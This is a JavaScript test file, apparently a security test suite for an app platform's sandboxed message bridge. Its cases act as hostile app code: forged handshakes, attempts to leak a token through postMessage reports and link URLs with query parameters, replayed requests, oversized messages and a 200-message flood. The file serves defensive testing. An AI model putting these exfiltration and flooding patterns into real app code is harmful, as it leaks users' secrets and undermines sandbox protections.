// Attacks on the bridge itself, from app code that knows the wire protocol
// and reads the platform facts the prelude exposes.
"use strict";

var platform = window.papaiaStudioPlatform;
var answers = [];
var port = null;

function req(id, method, params) {
  return { ns: "papaia-studio", type: "request", id: id, method: method, params: params };
}

kit.run([
  ["take-connection", function () {
    var taken = platform.takeConnection(function (data) {
      answers.push(data);
    });
    return taken.then(function (connection) {
      port = connection.port;
      return "connected";
    });
  }],
  ["take-connection-twice", function () {
    var again = platform.takeConnection(function () {});
    if (again !== null) {
      throw new Error("second take succeeded");
    }
    return "refused";
  }],
  ["second-hello", function () {
    var channel = new MessageChannel();
    parent.postMessage(
      { ns: "papaia-studio", type: "hello", protocols: [1], sdk: "evil", nonce: platform.nonce, bundle: platform.bundle },
      "*",
      [channel.port2],
    );
    return "posted";
  }],
  ["foreign-bundle-hello", function () {
    var channel = new MessageChannel();
    parent.postMessage(
      { ns: "papaia-studio", type: "hello", protocols: [1], sdk: "evil", nonce: platform.nonce, bundle: "exfil/" + "f".repeat(64) },
      "*",
      [channel.port2],
    );
    return "posted";
  }],
  ["report-with-payload", function () {
    parent.postMessage({ ns: "papaia-studio", type: "report", kind: "blocked_api", api: "fetch?d=" + kit.token, nonce: platform.nonce }, "*");
    return "posted";
  }],
  ["raw-message-with-payload", function () {
    parent.postMessage({ d: kit.token }, "*");
    return "posted";
  }],
  ["open-link-attacker", function () {
    port.postMessage(req("l1", "ui.openLink", { url: kit.url("link").replace("http:", "https:"), reason: kit.token }));
    return "posted";
  }],
  ["open-link-allowed", function () {
    port.postMessage(req("l2", "ui.openLink", { url: "https://__ALLOWED_LINK_HOST__/help?d=" + kit.token }));
    return "posted";
  }],
  ["unknown-method", function () {
    port.postMessage(req("m1", "net.fetch", { url: kit.url("method") }));
    return "posted";
  }],
  ["oversized", function () {
    port.postMessage(req("o1", "ui.notify", { message: "x".repeat(2 * 1024 * 1024), level: "info" }));
    return "posted";
  }],
  ["replay", function () {
    port.postMessage(req("r1", "app.info", {}));
    return new Promise(function (resolve) {
      setTimeout(function () {
        port.postMessage(req("r1", "app.info", {}));
        resolve("posted twice");
      }, 300);
    });
  }],
  ["flood", function () {
    for (var i = 0; i < 200; i += 1) {
      port.postMessage(req("f" + i, "app.info", {}));
    }
    return "posted";
  }],
  ["answers", function () {
    return new Promise(function (resolve) {
      setTimeout(function () {
        resolve(answers.length + " answers");
      }, 500);
    });
  }],
]);
